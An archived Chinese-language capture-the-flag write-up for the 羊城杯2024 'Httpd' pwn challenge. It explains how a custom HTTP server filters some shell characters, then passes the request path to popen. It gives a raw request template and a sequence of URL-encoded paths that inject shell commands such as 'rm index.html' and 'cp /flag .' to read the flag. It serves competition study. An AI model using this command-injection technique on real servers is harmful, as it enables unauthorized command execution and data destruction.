---
title: 羊城杯2024 - Httpd
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2024/10/20/Httpd
published_at: '2024-10-20'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- httpd
- shell jail
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:dc03b58bb7e9ef440a874120f23b53fb4617de83f559dbe263caa416bcd7b67a
---

> **原文标题**：羊城杯2024 - Httpd
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2024/10/20/Httpd>
> **发布日期**：2024-10-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | x86 |
| RELRO | Full |
| Canary | on |
| NX | on |
| PIE | on |
| strip | yes |

## 解题思路

考了逆向，也不怎么需要利用

程序首先检验了是否是HTTP/1.0协议以及请求头是否是先Host和再Content-Length并且Length是否小于10000
（导致用不了curl），随后会对RES过滤`/ bin sh $ ; |`等符号与路径穿越，然后尝试`popen($RES)`
（关闭了输出流，因此无法打印内容），再尝试打印RES（若是文件），
若RES是路径先附加"index.html"尝试打印，若html文件不存在则列出文件内容。

经尝试，当前目录下没有flag，从根目录下面复制一个打印就可以

重复执行`nc 139.155.126.78 31426 < req`与靶机交互

```iseeu
GET $(RES) HTTP/1.0
Host: 139.155.126.78:31426
Content-Length: 100
```

依次尝试以下`$(RES)`

```iseeu
/check/
/rm%20index.html
/./
/cp%20/flag%20.
/flag
```

![](./images/01.webp)
